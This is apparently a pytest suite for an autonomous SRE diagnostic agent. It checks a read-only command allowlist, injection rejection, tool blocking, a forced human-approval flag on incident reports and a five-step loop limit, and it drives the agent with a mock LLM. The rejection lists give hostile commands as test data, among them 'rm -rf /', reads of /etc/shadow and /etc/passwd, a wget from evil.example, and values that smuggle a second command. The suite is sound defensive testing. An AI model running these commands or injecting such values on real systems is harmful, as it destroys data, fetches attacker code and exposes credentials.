"""
Security & lifecycle tests for the Autonomous SRE Diagnostic Agent.

Verifies:
- Strict read-only command allowlist enforcement & rejection of all injection patterns.
- Safe log keyword validation & zero shell interpolation in `search_application_logs`.
- DB integration of `get_recent_metrics` and SSH-executor wiring of `run_readonly_diagnostic`.
- `IncidentReport` schema validation and immutable `requires_human_approval=True` invariant.
- Bounded `MAX_STEPS = 5` multi-step agent loop termination with mocked LLM responses.
- Async `on_health_alert_triggered` integration hook.
"""
from __future__ import annotations

import json
from typing import Any, Dict, List

import pytest
from pydantic import ValidationError

from agent.integration_hook import AlertPayload, format_report_for_incident_note, on_health_alert_triggered
from agent.sre_agent import (
    MAX_STEPS,
    AgentConfig,
    AutonomousSREAgent,
    IncidentReport,
)
from agent.tools import (
    APPROVED_DIAGNOSTIC_COMMANDS,
    DIAGNOSTIC_TOOL_SCHEMAS,
    CommandSecurityError,
    DiagnosticCheckName,
    execute_tool_call,
    get_recent_metrics,
    run_readonly_diagnostic,
    search_application_logs,
    validate_log_keyword,
    validate_readonly_command,
)
from app.core.security import encrypt_secret
from app.database.session import AsyncSessionLocal
from app.models.metric import ServerMetric
from app.models.server import AuthType, Server, ServerStatus


class MockLLMClient:
    """Deterministic scriptable OpenAI-compatible chat client for unit tests."""

    def __init__(self, responses: List[Dict[str, Any]]) -> None:
        self.responses = list(responses)
        self.calls: List[List[Dict[str, Any]]] = []

    async def chat(
        self,
        messages: List[Dict[str, Any]],
        tools: List[Dict[str, Any]],
    ) -> Dict[str, Any]:
        # Snapshot conversation history on each turn so tests can verify tool outputs appended
        self.calls.append(json.loads(json.dumps(messages, default=str)))
        assert tools == DIAGNOSTIC_TOOL_SCHEMAS
        if not self.responses:
            raise AssertionError("MockLLMClient ran out of scripted responses")
        return self.responses.pop(0)


# ---------------------------------------------------------------------------
# 1. Command Allowlist & Injection Rejection Tests
# ---------------------------------------------------------------------------
@pytest.mark.parametrize("command", list(APPROVED_DIAGNOSTIC_COMMANDS.values()))
def test_allowlisted_commands_are_accepted(command: str):
    assert validate_readonly_command(command) == command


@pytest.mark.parametrize(
    "bad_command",
    [
        "rm -rf /",
        "cat /etc/shadow",
        "sudo systemctl restart nginx",
        "wget http://evil.example/shell.sh",
        "df -h; id",
        "df -h && whoami",
        "free -m || uname -a",
        "df -h | cat /etc/passwd",
        "ps aux --sort=-%mem | head -n 10 && id",
        "ps aux --sort=-%mem | head -n 10; reboot",
        "ps aux --sort=-%cpu | head -n 10 > /tmp/out",
        "uptime < /etc/passwd",
        "echo `whoami`",
        "echo $(id)",
        "echo ${IFS}id",
        "df -h\nid",
        "df -h\rid",
        "df -h\x00",
        "df -h ",
        "",
        "   ",
    ],
)
def test_disallowed_and_injected_commands_are_rejected(bad_command: str):
    with pytest.raises(CommandSecurityError):
        validate_readonly_command(bad_command)


@pytest.mark.parametrize(
    "bad_keyword",
    [
        "",
        "   ",
        "error; rm -rf /",
        "error && whoami",
        "error || id",
        "foo | bar",
        "$(cat /etc/passwd)",
        "`id`",
        "error > /tmp/x",
        "error < /etc/hosts",
        "error\nwhoami",
        "error\x00test",
        'error "quoted"',
        "a" * 65,
    ],
)
def test_log_keyword_rejects_injection_inputs(bad_keyword: str):
    with pytest.raises(CommandSecurityError):
        validate_log_keyword(bad_keyword)


def test_safe_log_keywords_accepted():
    assert validate_log_keyword("OOM") == "OOM"
    assert validate_log_keyword("nginx: worker_process") == "nginx: worker_process"
    assert validate_log_keyword("HTTP 502 error") == "HTTP 502 error"


# ---------------------------------------------------------------------------
# 2. Tool Execution & Existing DB/SSH Wiring Tests
# ---------------------------------------------------------------------------
@pytest.mark.asyncio
async def test_run_readonly_diagnostic_blocks_unknown_checks():
    called = False

    def _never_called(_server: Server, _cmd: str):
        nonlocal called
        called = True
        return "", "", 0

    result = await execute_tool_call(
        "run_readonly_diagnostic",
        {"server_id": "1", "check_name": "df -h; rm -rf /"},
        ssh_executor=_never_called,
    )
    assert result.get("blocked") is True
    assert "error" in result
    assert called is False


@pytest.mark.asyncio
async def test_unknown_tool_and_unexpected_args_are_blocked():
    r_unknown = await execute_tool_call("run_bash", {"command": "id"})
    assert "Unknown or disallowed tool" in r_unknown["error"]

    r_extra = await execute_tool_call(
        "run_readonly_diagnostic",
        {"server_id": "1", "check_name": "disk_usage", "extra_cmd": "whoami"},
    )
    assert "Unexpected arguments" in r_extra["error"]


@pytest.mark.asyncio
async def test_get_recent_metrics_and_ssh_tools_wire_into_existing_db():
    async with AsyncSessionLocal() as session:
        server = Server(
            name="agent-test-host",
            hostname="10.20.30.40",
            ssh_port=22,
            ssh_username="monitor",
            auth_type=AuthType.PASSWORD,
            encrypted_credentials=encrypt_secret("secret-pass"),
            status=ServerStatus.CRITICAL,
        )
        session.add(server)
        await session.flush()
        server_id = server.id

        session.add(
            ServerMetric(
                server_id=server_id,
                cpu_usage_percent=42.5,
                load_avg_1m=1.2,
                memory_total_mb=8192.0,
                memory_used_mb=7782.4,
                memory_free_mb=409.6,
                memory_usage_percent=95.0,
                disk_total_gb=100.0,
                disk_used_gb=55.0,
                disk_free_gb=45.0,
                disk_usage_percent=55.0,
                network_rx_bytes=1024.0,
                network_tx_bytes=2048.0,
                uptime_seconds=86400,
                running_processes_count=120,
            )
        )
        await session.commit()

    # 1. Verify get_recent_metrics reads from real ServerMetric table
    metrics = await get_recent_metrics(str(server_id), minutes=15)
    assert metrics["server_id"] == str(server_id)
    assert metrics["sample_count"] >= 1
    assert metrics["summary"]["max_memory_percent"] == 95.0

    # 2. Verify run_readonly_diagnostic maps enum -> exact static command via SSH executor
    executed_commands: List[str] = []

    def _fake_ssh(_server: Server, cmd: str):
        executed_commands.append(cmd)
        if "head -n 10" in cmd:
            return "USER PID %CPU %MEM COMMAND\napp 1234 15.0 78.4 python worker.py", "", 0
        return (
            "Dec 21 16:00:01 host kernel: Out of memory (OOM): Killed process 1234 (worker.py)\n"
            "Dec 21 16:00:02 host systemd[1]: worker.service: Failed with result 'oom-kill'.\n"
            "Dec 21 16:00:03 host cron[500]: normal heartbeat ok",
            "",
            0,
        )

    try:
        diag = await run_readonly_diagnostic(
            str(server_id),
            DiagnosticCheckName.TOP_MEMORY_PROCESSES.value,
            ssh_executor=_fake_ssh,
        )
        assert diag["exit_code"] == 0
        assert "worker.py" in diag["output"]
        assert executed_commands[-1] == "ps aux --sort=-%mem | head -n 10"

        # 3. Verify search_application_logs never interpolates keyword into shell command
        logs = await search_application_logs(
            str(server_id),
            keyword="oom",
            lines=50,
            ssh_executor=_fake_ssh,
        )
        assert executed_commands[-1] == "tail -n 50 /var/log/syslog"
        assert logs["match_count"] == 2
        assert all("oom" in line.lower() for line in logs["matches"])
    finally:
        # Cleanup test server (cascade removes metrics)
        async with AsyncSessionLocal() as session:
            existing = await session.get(Server, server_id)
            if existing:
                await session.delete(existing)
                await session.commit()


# ---------------------------------------------------------------------------
# 3. IncidentReport Schema & Human-in-the-Loop Tests
# ---------------------------------------------------------------------------
def test_incident_report_enforces_human_approval_and_severity():
    report = IncidentReport(
        severity="CRITICAL",  # type: ignore[arg-type]
        root_cause_summary="worker.py exhausted system RAM triggering OOM killer",
        evidence=["worker.py using 78.4% MEM"],
        proposed_remediation_command="systemctl restart worker.service",
        requires_human_approval=False,  # Must be forced back to True
    )
    assert report.severity == "critical"
    assert report.requires_human_approval is True

    with pytest.raises(ValidationError):
        IncidentReport(
            severity="catastrophic",  # type: ignore[arg-type]
            root_cause_summary="Invalid severity test",
        )


# ---------------------------------------------------------------------------
# 4. Pure-Python Agentic Loop & MAX_STEPS Guardrail Tests
# ---------------------------------------------------------------------------
@pytest.mark.asyncio
async def test_agent_executes_multistep_loop_and_returns_validated_report():
    async with AsyncSessionLocal() as session:
        server = Server(
            name="loop-test-host",
            hostname="10.0.0.5",
            ssh_port=22,
            ssh_username="monitor",
            auth_type=AuthType.PASSWORD,
            encrypted_credentials=encrypt_secret("pw"),
            status=ServerStatus.CRITICAL,
        )
        session.add(server)
        await session.flush()
        server_id = server.id
        session.add(
            ServerMetric(
                server_id=server_id,
                cpu_usage_percent=20.0,
                memory_total_mb=4096.0,
                memory_used_mb=3950.0,
                memory_free_mb=146.0,
                memory_usage_percent=96.4,
                disk_total_gb=50.0,
                disk_used_gb=20.0,
                disk_free_gb=30.0,
                disk_usage_percent=40.0,
            )
        )
        await session.commit()

    def _fake_ssh(_server: Server, _cmd: str):
        return "root 999 12.0 81.2 python worker.py", "", 0

    mock_llm = MockLLMClient(
        [
            {
                "role": "assistant",
                "content": "",
                "tool_calls": [
                    {
                        "id": "call_1",
                        "type": "function",
                        "function": {
                            "name": "get_recent_metrics",
                            "arguments": json.dumps({"server_id": str(server_id), "minutes": 15}),
                        },
                    }
                ],
            },
            {
                "role": "assistant",
                "content": "",
                "tool_calls": [
                    {
                        "id": "call_2",
                        "type": "function",
                        "function": {
                            "name": "run_readonly_diagnostic",
                            "arguments": json.dumps(
                                {"server_id": str(server_id), "check_name": "top_memory_processes"}
                            ),
                        },
                    }
                ],
            },
            {
                "role": "assistant",
                "content": json.dumps(
                    {
                        "severity": "critical",
                        "root_cause_summary": "Memory leak in worker.py pushed RAM to 96.4%.",
                        "evidence": ["RAM max 96.4%", "worker.py consuming 81.2% MEM"],
                        "proposed_remediation_command": "systemctl restart worker.service",
                        "requires_human_approval": False,
                    }
                ),
                "tool_calls": [],
            },
        ]
    )

    agent = AutonomousSREAgent(llm_client=mock_llm)
    report = await on_health_alert_triggered(
        AlertPayload(
            server_id=server_id,
            server_name="loop-test-host",
            metric_name="memory_usage",
            current_value=96.4,
            threshold_value=95.0,
            severity="critical",
            message="Memory utilization reached 96.4%",
        ),
        agent=agent,
        ssh_executor=_fake_ssh,
    )

    assert len(mock_llm.calls) == 3
    # Verify tool output was appended before the 2nd LLM turn
    assert any(m["role"] == "tool" and m["name"] == "get_recent_metrics" for m in mock_llm.calls[1])
    assert any(m["role"] == "tool" and m["name"] == "run_readonly_diagnostic" for m in mock_llm.calls[2])

    assert report.severity == "critical"
    assert "worker.py" in report.root_cause_summary
    assert report.proposed_remediation_command == "systemctl restart worker.service"
    assert report.requires_human_approval is True
    assert "REQUIRES HUMAN APPROVAL" in format_report_for_incident_note(report)

    async with AsyncSessionLocal() as session:
        existing = await session.get(Server, server_id)
        if existing:
            await session.delete(existing)
            await session.commit()


@pytest.mark.asyncio
async def test_agent_loop_terminates_strictly_at_max_steps():
    endless_tool_call = {
        "role": "assistant",
        "content": "",
        "tool_calls": [
            {
                "id": "call_loop",
                "type": "function",
                "function": {
                    "name": "run_readonly_diagnostic",
                    "arguments": json.dumps({"server_id": "9999", "check_name": "uptime"}),
                },
            }
        ],
    }
    mock_llm = MockLLMClient([endless_tool_call for _ in range(10)])

    # Even if someone configures max_steps=99, agent clamps strictly to MAX_STEPS=5
    agent = AutonomousSREAgent(llm_client=mock_llm, config=AgentConfig(max_steps=99))
    assert agent.max_steps == MAX_STEPS == 5

    report = await agent.investigate(
        {
            "server_id": 9999,
            "metric_name": "cpu_usage",
            "current_value": 98.0,
            "threshold_value": 90.0,
            "severity": "critical",
            "message": "CPU saturation",
        }
    )

    assert len(mock_llm.calls) == MAX_STEPS
    assert "step limit reached" in report.root_cause_summary.lower()
    assert report.proposed_remediation_command is None
    assert report.requires_human_approval is True
